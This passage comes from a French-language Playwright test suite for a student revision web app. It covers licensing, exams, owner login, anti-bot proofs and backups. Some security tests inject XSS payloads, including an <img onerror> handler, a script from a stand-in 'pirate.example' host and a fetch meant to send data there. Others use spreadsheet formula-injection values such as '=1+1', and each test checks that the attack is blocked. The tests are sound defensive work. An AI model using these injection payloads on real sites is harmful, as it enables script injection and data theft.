    const t = await phone('play', { status: statut(2), offer: { offer: Date.now() + JOUR, moncash: true } }, { ...actif(2), url: '/app.html?src=play' }); await t.p.waitForSelector('#renew:visible'); assert.ok(!(await t.p.isVisible('#btnRenew')));
    await t.p.click('#badgePlan'); await t.p.waitForTimeout(200); assert.doesNotMatch(await t.p.innerText('#premiumModal'), /gourdes|MonCash|paie /i); assert.ok(!t.calls.some((c) => c[0] === 'offer')); await t.c.close();
  });
  await step('propriétaire : offrir 30 jours, une seule fois par paiement', async () => {
    let given = false; const l = { id: '1', student: 'Marie', pay_ref: 'TX123456', code: 'CT-OLD', days: 30, activated_at: '2026-12-01', expires_at: '2026-12-31', bound: true };
    const t = await phone('cadeau', { 'admin/ping': { ok: true, ai: true, offer: null }, 'admin/list': { licenses: [l, { ...l, id: '2', pay_ref: 'BONUS-X' }] }, 'admin/issue': () => (given ? { error: 'ref_used', status: 409, student: 'Marie' } : (given = true, { code: 'CT-CADEAU' })) });
    await t.p.evaluate(() => { $('ownerModal').hidden = false; $('ownerPass').value = 'essai'; $('ownerLogin').requestSubmit(); }); await t.p.waitForSelector('.license');
    assert.equal(await t.p.locator('text=Offrir 30 jours').count(), 1); await t.shot('proprietaire'); await t.p.click('text=Offrir 30 jours'); await t.p.waitForSelector('#newCode:visible');
    assert.deepEqual(t.calls.find((c) => c[0] === 'admin/issue')[1], { student: 'Marie', ref: 'BONUS-TX123456', days: 30 }); assert.match(decodeURIComponent(await t.p.getAttribute('#newCode a', 'href')), /CT-CADEAU/); await t.p.waitForTimeout(200); await t.shot('cadeau');
    await t.p.click('text=Offrir 30 jours'); await t.p.waitForFunction(() => /cadeau a déjà été donné/.test($('toast').textContent)); await t.c.close();
  });
  await step('propriétaire : supprimer un code désactivé ou expiré, jamais un code actif', async () => {
    const l = { id: '1', student: 'Marie', pay_ref: 'TX123456', code: 'CT-ACTIF', days: 30, activated_at: '2026-12-01', expires_at: '2026-12-31', bound: true };
    let licenses = [l, { ...l, id: '2', student: 'Paul', code: 'CT-COUPE', revoked: true }, { ...l, id: '3', student: 'Anne', code: 'CT-FINI', expired: true }];
    const t = await phone('supprimer', { 'admin/ping': { ok: true, ai: true, offer: null }, 'admin/list': () => ({ licenses }), 'admin/delete': (b) => { licenses = licenses.filter((x) => x.id !== b.id); return { ok: true }; } });
    await t.p.evaluate(() => { $('ownerModal').hidden = false; $('ownerPass').value = 'essai'; $('ownerLogin').requestSubmit(); }); await t.p.waitForSelector('.license');
    const btn = (name) => t.p.locator('.license', { hasText: name }).getByRole('button', { name: 'Supprimer', exact: true });
    assert.deepEqual([await btn('Marie').count(), await btn('Paul').count(), await btn('Anne').count()], [0, 1, 1]); await btn('Anne').scrollIntoViewIfNeeded(); await t.shot('supprimer');
    await t.p.evaluate(() => { window.confirm = (q) => { window.question = q; return false; }; }); await btn('Paul').click(); assert.match(await t.p.evaluate(() => window.question), /Paul.*définitivement/s); assert.ok(!t.calls.some((c) => c[0] === 'admin/delete'));
    await t.p.evaluate(() => { window.confirm = () => true; }); await btn('Paul').click(); await t.p.waitForFunction(() => document.querySelectorAll('.license').length === 2);
    assert.deepEqual(t.calls.find((c) => c[0] === 'admin/delete')[1], { id: '2' }); await t.c.close();
  });
  await step('examen : 4 parties, énoncé visible, une heure, points par question', async () => {
    const o = (q, points, x = {}) => ({ type: 'open', q, points, ...x });
    const questions = [...Array.from({ length: 10 }, (_, i) => ({ type: 'qcm', q: 'Choix ' + i, options: ['a', 'b', 'c', 'd'], points: 0.5, ...(i ? {} : { part: 'Partie 1 : choix multiples' }) })), o('Définis A', 1, { part: 'Partie 2 : questions courtes' }), o('Cite B', 1), o('Pourquoi C', 1), o('Calcule D', 2, { part: 'Partie 3 : exercice', statement: 'Une plante reçoit :\n- 10 lux\n- 20 lux' }), o('Compare E', 2), o('Conclus F', 2), o('Rédige G', 6, { part: 'Partie 4 : réponse rédigée' })];
    const details = questions.map((q) => (q.type === 'qcm' ? { type: 'qcm', points: 0.5, max: 0.5, correct: 0, why: 'ok' } : { type: 'open', points: 0.5, max: q.points, comment: 'Bien', model: 'M' }));
    const t = await phone('examen', { status: statut(20), exam: { id: 'X1', questions, secondsLeft: 3600 }, submit: { result: { score: 8.5, max: 20, details }, answers: [] } }, actif(20));
    await t.p.fill('#courseTitle', 'Plantes'); await t.p.fill('#courseText', 'plante '.repeat(119)); await t.p.click('[data-tab=reviser]'); await t.p.click('[data-sub=exam]');
    await t.p.click('text=Commencer l\'examen'); await t.p.waitForSelector('text=Il faut un cours d\'au moins 120 mots.'); assert.ok(!t.calls.some(([n]) => n === 'exam'));
    await t.p.evaluate(() => { current().text += ' plante'; $('courseText').value = current().text; });
    assert.match(await t.p.innerText('#view-exam'), /1 heure|60 minutes/); assert.equal(await t.p.textContent('#examTimer'), '60:00');
    await t.p.click('text=Commencer l\'examen'); await t.p.waitForSelector('#examBody .q');
    assert.deepEqual(await t.p.locator('#examBody h3').allTextContents(), ['Partie 1 : choix multiples', 'Partie 2 : questions courtes', 'Partie 3 : exercice', 'Partie 4 : réponse rédigée']);
    assert.match(await t.p.innerText('#examBody .enonce'), /reçoit :\n- 10 lux\n- 20 lux/); const txt = await t.p.innerText('#examBody'); assert.match(txt, /1\. Choix 0 \(0,5 pt\)/); assert.match(txt, /17\. Rédige G \(6 pts\)/);
    await t.p.locator('#examBody .enonce').scrollIntoViewIfNeeded(); await t.shot('examen'); await t.p.click('text=Rendre ma copie'); await t.p.waitForSelector('#examBody .score');
    assert.match(await t.p.innerText('#examBody'), /8,5 \/ 20/); assert.match(await t.p.innerText('#examBody'), /0,5\/6/); await t.shot('examen-corrige');
    // La note est à l'écran ; si l'étudiant lit autre chose pendant la correction, sa page ne bouge pas.
    assert.ok(await t.p.evaluate(() => { const r = document.querySelector('#examBody .score').getBoundingClientRect(); return r.top >= 0 && r.bottom <= innerHeight; }), 'note hors de l\'écran après la correction');
    await t.p.click('[data-sub=notes]'); assert.equal(await t.p.evaluate(async () => { Object.assign(current().exam, { result: null, done: true }); document.body.style.minHeight = '3000px'; window.scrollTo(0, 500); await submitTest(current().id, 'exam'); return current().exam.result ? scrollY : 'pas corrigé'; }), 500); await t.c.close();
  });
  await step('panne du serveur : le numéro d\'erreur est affiché, pas pour un simple refus', async () => {
    const t = await phone('numero', { status: statut(20) }, actif(20)); await t.p.waitForTimeout(200);
    const say = (code, data) => t.p.evaluate(([c, d]) => explain(new ApiError(c, d)), [code, data]);
    assert.match(await say('db_error', { req: 'ab12cd34', status: 503 }), /Réessaie dans un instant\. \(erreur n° ab12cd34\)$/);
    assert.doesNotMatch(await say('invalid', { req: 'ab12cd34', status: 404 }), /ab12cd34/); await t.c.close();
    const u = await phone('numero2', { status: statut(20), notes: { error: 'ai_invalid', req: 'ab12cd34', status: 502 } }, actif(20));
    await u.p.fill('#courseText', COURSE); await u.p.click('#btnGenerate'); await u.p.waitForFunction(() => document.body.innerText.includes('ab12cd34')); await u.c.close();
  });
  await step('dans le cadre d\'un autre site : l\'appli et la page propriétaire ne s\'ouvrent pas', async () => {
    const c = await browser.newContext({ serviceWorkers: 'block' }), p = await c.newPage(), other = base.replace('localhost', '127.0.0.1');
    for (const url of ['/app.html', '/prop.html']) {
      await p.goto(other + '/privacy.html');
      await p.evaluate((src) => { document.body.innerHTML = ''; const i = document.createElement('iframe'); i.src = src; i.width = 400; i.height = 700; document.body.append(i); }, base + url);
      await p.waitForTimeout(1200); const f = p.frames()[1];
      assert.equal(await f.locator('button, input').count(), 0, url); assert.match(await f.locator('body').innerText(), /Ouvrir Cahier Turbo/, url);
      const [neuf] = await Promise.all([c.waitForEvent('page'), f.click('a')]); await neuf.waitForSelector('#badgePlan', { state: 'attached' }); await neuf.close();
    }
    await c.close();
  });
  await step('avant le premier envoi à l\'IA : avertissement, une seule fois ; refuser n\'envoie rien', async () => {
    const long = (COURSE + ' ').repeat(400), png = { name: 'p.png', mimeType: 'image/png', buffer: Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64') };
    const t = await phone('avertir', { status: statut(20), notes: { notes: '## Titre', cards: [] }, chat: { answer: 'ok' }, ocr: { text: 'lu' } }, actif(20)), { p } = t;
    await p.evaluate(() => { window.dit = []; window.oui = false; window.confirm = (q) => { window.dit.push(q); return window.oui || !/services d'IA/.test(q); }; });
    const ia = () => t.calls.filter(([n]) => ['notes', 'chat', 'ocr', 'quiz', 'exam'].includes(n)).length, avis = () => p.evaluate(() => window.dit.filter((q) => /services d'IA/.test(q)).length);
    await p.fill('#courseText', long);
    await p.click('#btnGenerate'); await p.waitForTimeout(150); assert.deepEqual([ia(), await avis()], [0, 1], 'fiche'); assert.match(await p.textContent('#toast'), /Rien n'a été envoyé/); assert.ok(await p.isEnabled('#btnGenerate'));
    await p.setInputFiles('#galleryInput', png); await p.waitForTimeout(150); assert.deepEqual([ia(), await avis()], [0, 2], 'photo');
    for (const k of ['quiz', 'exam']) await p.evaluate((k) => startTest(k), k); assert.deepEqual([ia(), await avis()], [0, 4], 'épreuves');
    await p.evaluate(() => { $('chatInput').value = 'Pourquoi ?'; return askTutor(new Event('submit')); }); assert.deepEqual([ia(), await avis()], [0, 5], 'tuteur'); assert.equal(await p.inputValue('#chatInput'), 'Pourquoi ?');
    assert.match(await p.evaluate(() => window.dit[0]), /Google/); assert.match(await p.evaluate(() => window.dit[0]), /rien de personnel/);
    await p.evaluate(() => { window.oui = true; }); await p.click('#btnGenerate'); await p.waitForFunction(() => /Révisions prêtes/.test($('toast').textContent)); assert.ok(ia() > 0); assert.equal(await avis(), 6);
    const n = ia(); await p.evaluate(() => { window.oui = false; $('chatInput').value = 'Encore ?'; return askTutor(new Event('submit')); }); assert.equal(ia(), n + 1); assert.equal(await avis(), 6); await t.c.close();
  });
  await step('anti-robot : une preuve neuve par demande, jamais en Premium, et rien ne bloque sans elle', async () => {
    const seed = { ct_ai_ok: true }, faux = "let n = 0, f; window.turnstile = { render: (b, o) => { f = o; window.boite = b; return 'w'; }, reset() {}, execute() { (window.vu ||= []).push(boite.checkVisibility()); setTimeout(() => f.callback('preuve' + ++n), 20); } };";
    const essai = async (check, script, opts) => {
      const t = await phone('robot', { healthz: { check }, status: statut(20), notes: { notes: 'N', cards: [] } }, opts), seen = [];
      await t.p.route('https://challenges.cloudflare.com/**', (r) => (script ? r.fulfill({ contentType: 'text/javascript', body: script }) : r.abort()));
      t.p.on('request', (r) => { if (r.url().endsWith('/ct/notes')) seen.push(r.headers()['x-ct-proof'] || ''); });
      await t.p.evaluate(() => Promise.all([api('notes', {}), api('notes', {}), api('chat', {})]));
      // Le cadre se montre à chaque vérification (la case peut servir), puis ne reste jamais sur les fiches.
      if (seen.join('')) assert.deepEqual(await t.p.evaluate(() => [vu, boite.checkVisibility()]), [[true, true], false], 'cadre');
      await t.c.close(); return seen.sort();
    };
    assert.deepEqual(await essai('cle', faux, { seed }), ['preuve1', 'preuve2']); assert.deepEqual(await essai('', faux, { seed }), ['', '']);
    assert.deepEqual(await essai('cle', null, { seed }), ['', '']); assert.deepEqual(await essai('cle', faux, actif(20)), ['', '']);
    const t = await phone('robot', { notes: { error: 'rate_limited', window: 86400, scope: 'proof', status: 429 } }, { seed }); assert.match(await t.p.evaluate(() => api('notes', {}).catch(explain)), /pas un robot/); await t.c.close();
  });
  await step('anti-robot : 30 secondes entières pour cocher quand la case apparaît, une seule fois par demande', async () => {
    // La case arrive après 10 s, et Cloudflare la remontre toutes les 5 s (« Résolution de problèmes ») : l'attente ne doit pas s'allonger sans fin.
    const essai = async (coche) => {
      const t = await phone('délai', { healthz: { check: 'cle' }, status: statut(20) }, { seed: { ct_ai_ok: true } });
      await t.p.route('https://challenges.cloudflare.com/**', (r) => r.fulfill({ contentType: 'text/javascript', body: "let f; window.turnstile = { render: (b, o) => { f = o; return 'w'; }, reset() {}, execute() { window.parti = true; for (let s = 10; s <= 90; s += 5) setTimeout(() => f['before-interactive-callback']?.(), s * 1000); if (" + coche + ") setTimeout(() => f.callback('preuve'), " + coche + " * 1000); } };" }));
      await t.p.clock.install(); await t.p.evaluate(() => { window.recu = null; newProof().then((p) => { recu = p; }); }); await t.p.waitForFunction(() => window.parti, null, { polling: 50 }).catch(() => {});
      const vu = []; for (const s of [19, 19, 7]) { await t.p.clock.runFor(s * 1000); vu.push(await t.p.evaluate(() => recu)); } await t.c.close(); return vu;
    };
    assert.deepEqual(await essai(35), [null, 'preuve', 'preuve'], 'cochée 25 s après son arrivée'); assert.deepEqual(await essai(0), [null, null, ''], 'ignorée');
  });
  await step('propriétaire : compteur des demandes et des pannes', async () => {
    const jour = (n) => new Date((Math.floor(Date.now() / JOUR) - n) * JOUR).toISOString(), d0 = jour(0), d1 = jour(1), ping = { ok: true, ai: true, offer: null };
    const stats = [['s-ok', d0, 412], ['f-all', d0, 390], ['s-rate_limited', d0, 9], ['s-rate_limited-net', d0, 3], ['s-ai_busy', d0, 21], ['s-ai_error', d0, 2], ['s-db_error', d0, 1], ['s-ok', d1, 35]].map(([key, window_start, hits]) => ({ key, window_start, hits }));
    const ouvre = async (list) => { const t = await phone('compteur', { 'admin/ping': ping, 'admin/list': list }); await t.p.evaluate(() => { $('ownerModal').hidden = false; $('ownerPass').value = 'essai'; $('ownerLogin').requestSubmit(); }); await t.p.waitForSelector('#codes p'); return t; };
    let t = await ouvre({ licenses: [], stats, freeMax: 1000 }); const txt = await t.p.innerText('#usage');
    for (const re of [/Demandes servies\s+412\s+35/, /Part gratuite \(1000 par jour\)\s+390\s+0/, /IA occupée\s+21\s+0/, /Wi-Fi plein\s+3\s+0/, /Site plein\s+0\s+0/, /Pannes\s+3\s+0/]) assert.match(txt, re);
    assert.ok(await t.p.evaluate(() => document.documentElement.scrollWidth <= innerWidth)); await t.p.locator('#usage').scrollIntoViewIfNeeded(); await t.shot('compteur'); await t.c.close();
    t = await ouvre({ licenses: [], stats: [], freeMax: 1000 }); assert.match(await t.p.innerText('#usage'), /Demandes servies\s+0\s+0/); await t.c.close();
    for (const list of [{ licenses: [], stats: null, freeMax: 1000 }, { licenses: [] }]) { t = await ouvre(list); assert.match(await t.p.innerText('#usage'), /indisponible/); await t.c.close(); }
  });
  await step('propriétaire : télécharger la liste de tous les codes, sans danger dans Excel', async () => {
    const l = { id: '1', student: 'Zoé; "la grande"', pay_ref: 'TX123456', code: 'CT-UN', days: 30, created_at: '2026-12-01T10:00:00Z', activated_at: '2026-12-02T10:00:00Z', expires_at: '2027-01-01T10:00:00Z', bound: true };
    const t = await phone('liste', { 'admin/ping': { ok: true, ai: true, offer: null }, 'admin/list': { licenses: [l, { ...l, id: '2', student: '=1+1', pay_ref: '@SUM(A1)', code: 'CT-DEUX', activated_at: null, expires_at: null }] } });
    await t.p.evaluate(() => { $('ownerModal').hidden = false; $('ownerPass').value = 'essai'; $('ownerLogin').requestSubmit(); }); await t.p.waitForSelector('.license');
    await t.p.fill('#codeSearch', 'Zoé'); await t.p.locator('#btnCodesFile').scrollIntoViewIfNeeded(); await t.shot('liste');
    const [dl] = await Promise.all([t.p.waitForEvent('download'), t.p.click('text=Télécharger la liste')]); assert.match(dl.suggestedFilename(), /^cahier-turbo-codes-\d{4}-\d\d-\d\d\.csv$/);
    const lines = fs.readFileSync(await dl.path(), 'utf8').split('\r\n'); assert.equal(lines[0], '\ufeff"Étudiant";"Transaction";"Code";"Jours";"Créé le";"État"');
    assert.match(lines[1], /^"Zoé; ""la grande""";"TX123456";"CT-UN";"30";"01\/12\/2026";"Actif jusqu'au 01\/01\/2027"$/); assert.match(lines[2], /^"'=1\+1";"'@SUM\(A1\)";"CT-DEUX";"30";"01\/12\/2026";"Pas encore activé"$/); assert.equal(lines.length, 3); await t.c.close();
  });
  await step('public : universitaires de 18 ans et plus, annoncé partout ; plus aucun « élève » affiché', async () => {
    const c = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c.newPage();
    for (const n of ['bienvenue', 'app', 'privacy']) {
      await p.goto(`${base}/${n}.html`); await p.evaluate(() => document.getElementById('lancement')?.remove());
      const phrase = p.getByText('Pour les étudiants universitaires, 18 ans et plus.').first(); assert.ok(await phrase.isVisible(), n);
      assert.doesNotMatch((await p.content()).replace(/(%[0-9A-F]{2})+/gi, decodeURIComponent), /élève/i, n); // y compris dans les liens WhatsApp await phrase.scrollIntoViewIfNeeded(); if (shots) await p.screenshot({ path: `${shots}/public-${n}.png` });
    }
    const js = fs.readFileSync(path.join(PUB, 'app.js'), 'utf8').split('\n').filter((l) => !/^\s*(\/\/|\/\*)/.test(l)).join('\n'); assert.doesNotMatch(js, /élève/i); await c.close();
  });
  await step('ordinateur : toute la largeur, « Faire ma fiche » visible sans descendre, rien qui se chevauche', async () => {
    for (const [width, height] of [[1440, 900], [1366, 768], [1000, 700]]) {
      const c = await browser.newContext({ viewport: { width, height }, locale: 'fr-FR', serviceWorkers: 'block' }), p = await c.newPage(), box = (q) => p.locator(q).boundingBox(), n = width + 'x' + height;
      p.on('dialog', (d) => d.accept()); await p.goto(base + '/app.html?go=1');
      const large = () => p.evaluate(() => document.documentElement.scrollWidth <= innerWidth);
      const go = await box('#btnGenerate'), menu = await box('.tabs'), marque = await box('.brand'), plan = await box('#badgePlan'), gauche = await box('#tab-cours .champ'), droite = await box('#tab-cours .paper');
      assert.ok(go.y + go.height <= height, n + ' : bouton caché'); assert.ok(gauche.x + gauche.width <= droite.x, n + ' : deux colonnes');
      assert.ok(marque.x + marque.width < menu.x && menu.x + menu.width < plan.x, n + ' : menu entre la marque et Premium'); assert.ok(await large(), n);
      await p.fill('#courseTitle', 'Photosynthèse'); await p.fill('#courseText', COURSE); await p.click('#btnGenerate'); await p.waitForSelector('#notesTools:visible');
      const cote = await box('.subtabs'), fiche = await box('#view-notes'); assert.ok(cote.x + cote.width <= fiche.x, n + ' : menu à côté de la fiche'); assert.ok(await large(), n);
      await p.click('[data-tab=biblio]'); assert.ok(await large(), n); await c.close();
    }
  });
  await step('iPhone : dire d\'ajouter l\'appli pour garder ses cahiers, seulement dans Safari sur iPhone ou iPad', async () => {
    // standalone : false dans Safari, true dans l'appli ajoutée à l'écran d'accueil, absent ailleurs. Un Mac n'a pas d'écran tactile.
    const ouvre = async (standalone, options) => {
      const c = await browser.newContext({ locale: 'fr-FR', serviceWorkers: 'block', ...options }), p = await c.newPage(); p.on('pageerror', (e) => errors.push('iphone ' + e.message));
      if (standalone !== undefined) await p.addInitScript((v) => Object.defineProperty(navigator, 'standalone', { value: v }), standalone);
      await p.goto(base + '/app.html?go=1'); await p.evaluate(() => $('lancement')?.remove()); return { p, c, n: await p.locator('#iphone:visible').count() };
    };
    const tactile = { hasTouch: true, isMobile: true, viewport: { width: 320, height: 640 } };
    for (const [nom, valeur, options] of [['appli installée', true, tactile], ['Android', undefined, devices['Pixel 7']], ['Mac', false, {}], ['PC', undefined, {}]]) {
      const { c, n } = await ouvre(valeur, options); assert.equal(n, 0, nom); await c.close();
    }
    const { p, c, n } = await ouvre(false, tactile); assert.equal(n, 1);
    const titre = p.locator('#iphone summary'); assert.match(await titre.textContent(), /iPhone.*perdre tes cahiers/); assert.ok((await titre.boundingBox()).height >= 44);
    assert.ok(!(await p.locator('#iphone li').first().isVisible())); await titre.focus(); await p.keyboard.press('Enter');
    const lu = await p.locator('#iphone').innerText(); for (const mot of ['7 jours', 'Partager', 'Sur l\'écran d\'accueil', 'Ouvrir comme app web', 'code Premium', 'Télécharger une copie', 'Restaurer une copie']) assert.ok(lu.includes(mot), mot);
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), 'déborde');
    await p.click('text=Voir un exemple'); await p.click('[data-tab=cours]'); assert.ok(await titre.isVisible(), 'reste visible avec un cahier'); await c.close();
  });
  await step('première visite : la page ne saute pas, un titre principal et une zone principale', async () => {
    const c = await browser.newContext({ ...devices['Pixel 7'], locale: 'fr-FR', serviceWorkers: 'block' }), p = await c.newPage();
    await p.addInitScript(() => { window.saut = 0; new PerformanceObserver((l) => l.getEntries().forEach((e) => { window.saut += e.value; })).observe({ type: 'layout-shift', buffered: true }); });
    await p.route('**/plus.js', async (r) => { await new Promise((f) => setTimeout(f, 700)); await r.continue(); }); // réseau lent
    await p.goto(base + '/app.html?go=1'); await p.waitForSelector('#welcome:visible'); await p.waitForTimeout(300);
    const saut = await p.evaluate(() => window.saut); assert.ok(saut < 0.1, 'saut ' + saut);
    assert.deepEqual(await p.locator('h1').allTextContents(), ['Cahier Turbo']); assert.equal(await p.locator('main #tab-cours').count(), 1); await c.close();
  });
  await step('propriétaire : mot de passe jamais gardé, connexion finie, déconnexion par le serveur', async () => {
    let fini = false; const ou = (ok) => () => (fini ? { error: 'unauthorized', status: 401 } : ok), vu = [];
    const { p, c, calls } = await phone('proprio', { 'admin/ping': ou({ ok: true, ai: true, offer: null }), 'admin/list': ou({ licenses: [], stats: null }), 'admin/logout': { ok: true } }, { seed: { ct_owner_pw: 'ancien-mot-de-passe' } });
    p.on('request', (r) => { if (r.url().includes('/ct/admin/')) vu.push(r.headers()['x-ct-admin']); });
    const garde = () => p.evaluate(() => JSON.stringify(localStorage)), entre = async () => { await p.fill('#ownerPass', 'mot-de-passe-essai'); await p.click('#btnLogin'); await p.waitForSelector('#ownerDash:visible'); };
    assert.doesNotMatch(await garde(), /ancien-mot/);
    await p.goto(base + '/prop.html'); await p.waitForSelector('#ownerModal:visible'); await entre(); await p.waitForTimeout(100);
    assert.deepEqual(vu, ['mot-de-passe-essai', 'session']); assert.doesNotMatch(await garde(), /mot-de-passe/);
    await p.goto(base + '/prop.html'); await p.waitForFunction(() => document.getElementById('badgePlan')?.textContent === 'Propriétaire'); assert.ok(!(await p.isVisible('#ownerModal')));
    fini = true; await p.click('#badgePlan'); await p.waitForSelector('#ownerLogin:visible'); assert.match(await p.textContent('#toast'), /connexion propriétaire est terminée/);
    fini = false; await entre();
    await p.route('**/admin/logout', (r) => r.abort()); await p.click('#btnOwnerOut'); await p.waitForSelector('#toast.bad'); assert.ok(await p.isVisible('#ownerDash'), 'sans réseau : reste connecté'); await p.unroute('**/admin/logout');
    await p.click('#btnOwnerOut'); await p.waitForSelector('#ownerModal', { state: 'hidden' }); assert.equal(calls.at(-1)[0], 'admin/logout'); assert.doesNotMatch(await garde(), /ct_owner/); await c.close();
  });
  await step('code caché : bloqué dans l\'appli et chez le propriétaire, sans gêner nos pages', async () => {
    const c = await browser.newContext({ serviceWorkers: 'block' }), p = await c.newPage(), refus = [];
    p.on('console', (m) => { if (/Content Security Policy/i.test(m.text())) refus.push(m.text()); });
    await p.route('https://pirate.example/**', (r) => r.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: 'window.pirate = "script externe"' }));
    for (const url of ['/app.html', '/prop.html']) {
      await p.goto(base + url); await p.waitForSelector('#btnTheme', { state: 'attached' }); await p.waitForTimeout(400); assert.deepEqual(refus, [], url);
      assert.equal(await p.evaluate(() => document.documentElement.dataset.css), url === '/prop.html' ? '1' : undefined);
      const vol = await p.evaluate(async () => {
        const s = document.createElement('script'), e = document.createElement('script'), d = document.createElement('div');
        s.textContent = 'window.pirate = "script écrit dans la page"'; e.src = 'https://pirate.example/x.js'; d.innerHTML = '<img src="x" onerror="window.pirate = 1">'; document.body.append(s, e, d);
        return fetch('https://pirate.example/vol').then(() => 'envoyé', () => 'bloqué');
      });
      await p.waitForTimeout(300); assert.equal(await p.evaluate(() => window.pirate), undefined, url); assert.equal(vol, 'bloqué'); refus.length = 0;
    }
    await c.close();
  });
  await step('rappel de sauvegarde : dès 3 cours pas encore copiés, l\'exemple ne compte pas', async () => {
    const cours = (n, x = {}) => ({ id: 'c_' + n, title: 'Cours ' + n, text: COURSE, ...x }), exemple = cours('ex', { example: true, source: COURSE });
    let t = await phone('copie2', {}, { seed: { ct_courses: [exemple, cours(1), cours(2)] } }); await t.p.waitForTimeout(200); assert.ok(!(await t.p.isVisible('#copie'))); await t.c.close();
    t = await phone('copie3', {}, { seed: { ct_courses: [exemple, cours(1), cours(2), cours(3)] } }); await t.p.waitForSelector('#copie:visible'); await t.shot('copie');
    assert.equal(await t.p.textContent('#copieText'), '3 cours sont seulement sur ce téléphone. Garde une copie.');
    const [dl] = await Promise.all([t.p.waitForEvent('download'), t.p.click('#btnCopie')]), fichier = fs.readFileSync(await dl.path(), 'utf8');
    assert.equal(JSON.parse(fichier).courses.length, 4); assert.ok(!(await t.p.isVisible('#copie')));
    await t.p.reload(); await t.p.waitForTimeout(200); assert.ok(!(await t.p.isVisible('#copie')), 'revient après la copie');
    await t.p.evaluate(() => { for (const i of [4, 5, 6]) createCourse('Cours ' + i, 'texte'); fillEditor(); showTab('cours'); }); assert.match(await t.p.textContent('#copieText'), /^3 cours/); assert.ok(await t.p.isVisible('#copie')); await t.c.close();
    t = await phone('copieRendue', {}); await t.p.click('[data-tab=biblio]'); await t.p.locator('#tab-biblio input[type=file]').setInputFiles({ name: 'b.json', mimeType: 'application/json', buffer: Buffer.from(fichier) });
    await t.p.waitForFunction(() => state.courses.length === 4); await t.p.click('[data-tab=cours]'); assert.ok(!(await t.p.isVisible('#copie')), 'cours restaurés : la copie existe déjà'); await t.c.close();
  });
  await step('rappel de sauvegarde : « Plus tard » le cache 7 jours, puis il revient', async () => {
    const cours = [1, 2, 3].map((n) => ({ id: 'c_' + n, title: 'Cours ' + n, text: COURSE })), { p, c } = await phone('plustard', {}, { seed: { ct_courses: cours } });
    const visible = async (jours) => { await p.clock.setFixedTime(Date.now() + jours * JOUR); await p.reload(); await p.waitForTimeout(200); return p.isVisible('#copie'); };
    await p.click('#btnPlusTard', { timeout: 3000 }); assert.ok(!(await p.isVisible('#copie'))); assert.match(await p.textContent('#toast'), /7 jours/);
    assert.equal(await p.evaluate(() => state.courses.some((x) => x.saved)), false, 'aucune copie faite');
    assert.ok(!(await visible(0))); assert.ok(!(await visible(6))); assert.ok(await visible(7)); await c.close();
  });
  await step('rappel de sauvegarde : sort dès « Nouveau cours » après le 3e cours écrit', async () => {
    const { p, c } = await phone('rappelNouveau', {}), vu = [];
    for (const n of [1, 2, 3]) { await p.fill('#courseText', 'texte ' + n); await p.click('#btnNew'); vu.push(await p.isVisible('#copie')); }
    assert.deepEqual(vu, [false, false, true]); assert.match(await p.textContent('#toast'), /Nouveau cours/); assert.equal(await p.inputValue('#courseText'), '');
    await p.click('#btnPlusTard'); await p.fill('#courseText', 'texte 4'); await p.click('#btnNew'); assert.ok(!(await p.isVisible('#copie')), '« Plus tard » respecté'); await c.close();
  });
  await step('cours sans titre : ses premiers mots servent de nom', async () => {
    const { p, c } = await phone('sanstitre', {}, { seed: { ct_courses: [{ id: 'c_a', title: '', text: '  ' + COURSE }, { id: 'c_b', title: '', text: '' }, { id: 'c_c', title: 'Mon titre', text: COURSE }] } });
    await p.click('[data-tab=biblio]'); assert.deepEqual(await p.locator('#library .book strong').allTextContents(), ['La photosynthèse permet aux plantes de', 'Cours sans titre', 'Mon titre']); await c.close();
  });
  await step('Premium de 30 jours : jamais 31, même si le téléphone retarde un peu', async () => {
    const reste = 30 * JOUR + 120000, { p, c } = await phone('trente', { status: { premium: true, until: Date.now() + reste } }, { seed: { ct_code: 'CT-AAAA', ct_premium: { until: Date.now() + reste } } });
    await p.waitForTimeout(200); assert.equal(await p.textContent('#badgePlan'), 'Premium (30 j)'); await c.close();
  });
  await step('confidentialité : seulement les services utilisés', async () => {
    const lu = fs.readFileSync(path.join(PUB, 'privacy.html'), 'utf8'); assert.doesNotMatch(lu, /Mistral/); assert.match(lu, /NVIDIA, Groq, OpenRouter ou Cloudflare/);
  });
  await step('aucune erreur JavaScript', async () => assert.deepEqual(errors, []));
  await browser.close(); srv.close();
})();
